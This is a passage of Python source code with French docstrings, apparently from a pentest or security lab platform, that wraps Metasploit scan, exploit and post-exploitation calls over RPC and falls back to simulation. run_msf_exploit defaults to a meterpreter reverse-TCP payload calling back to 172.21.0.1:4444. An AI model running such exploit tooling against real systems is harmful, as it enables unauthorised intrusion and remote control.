    started_at = datetime.now(timezone.utc).isoformat()
    t0 = datetime.now(timezone.utc)

    try:
        result = await run_real_msf_scan(target, module_type, module_name, payload, port)
    except Exception as e:
        logger.warning("MSF RPC unavailable, falling back to simulation: %s", e)
        result = await _simulate_msf_scan(target, module_type, module_name, payload, port, timeout)

    # Ensure common metadata fields are present
    result["scan_id"] = scan_id
    result["target"] = target
    result["duration_seconds"] = (datetime.now(timezone.utc) - t0).total_seconds()
    result["started_at"] = started_at
    result["completed_at"] = datetime.now(timezone.utc).isoformat()
    result.setdefault("module_type", module_type)
    result.setdefault("module", module_name or "")
    result.setdefault("status", "completed")
    result.setdefault("session_info", None)
    result.setdefault("modules_used", [])
    result.setdefault("results", [])
    result.setdefault("mitre_mapping", [])
    result.setdefault("error", None)

    return result


async def run_msf_exploit(
    target: str,
    exploit_module: str,
    payload: str | None = "linux/x64/meterpreter_reverse_tcp",
    port: int | None = None,
    lhost: str = "172.21.0.1",
    lport: int = 4444,
) -> dict[str, Any]:
    """
    Lance un exploit Metasploit spécifique.
    Tente d'abord une connexion réelle à msfrpc, sinon utilise la simulation.
    """
    scan_id = str(uuid4())
    started_at = datetime.now(timezone.utc).isoformat()
    t0 = datetime.now(timezone.utc)

    try:
        result = await run_real_msf_exploit(target, exploit_module, payload, port, lhost, lport)
    except Exception as e:
        logger.warning("MSF RPC unavailable, falling back to simulation: %s", e)
        result = await _simulate_msf_exploit(target, exploit_module, payload, port, lhost, lport)

    # Ensure common metadata fields are present
    result["scan_id"] = scan_id
    result["target"] = target
    result["duration_seconds"] = (datetime.now(timezone.utc) - t0).total_seconds()
    result["started_at"] = started_at
    result["completed_at"] = datetime.now(timezone.utc).isoformat()
    result.setdefault("module_type", "exploit")
    result.setdefault("module", exploit_module)
    result.setdefault("status", "completed")
    result.setdefault("session_info", None)
    result.setdefault("modules_used", [])
    result.setdefault("results", [])
    result.setdefault("mitre_mapping", [])
    result.setdefault("error", None)

    return result


async def run_msf_post(
    target: str,
    post_module: str,
    session_id: str | None = None,
) -> dict[str, Any]:
    """
    Lance un module post-exploitation Metasploit sur une session existante.
    Tente d'abord une connexion réelle à msfrpc, sinon utilise la simulation.
    """
    scan_id = str(uuid4())
    started_at = datetime.now(timezone.utc).isoformat()
    t0 = datetime.now(timezone.utc)

    try:
        result = await run_real_msf_post(target, post_module, session_id)
    except Exception as e:
        logger.warning("MSF RPC unavailable, falling back to simulation: %s", e)
        result = await _simulate_msf_post(target, post_module, session_id)

    # Ensure common metadata fields are present
    result["scan_id"] = scan_id
    result["target"] = target
    result["duration_seconds"] = (datetime.now(timezone.utc) - t0).total_seconds()
    result["started_at"] = started_at
    result["completed_at"] = datetime.now(timezone.utc).isoformat()
    result.setdefault("module_type", "post")
    result.setdefault("module", post_module)
    result.setdefault("status", "completed")
    result.setdefault("session_info", None)
    result.setdefault("modules_used", [])
    result.setdefault("results", [])
    result.setdefault("mitre_mapping", [])
    result.setdefault("error", None)

    return result
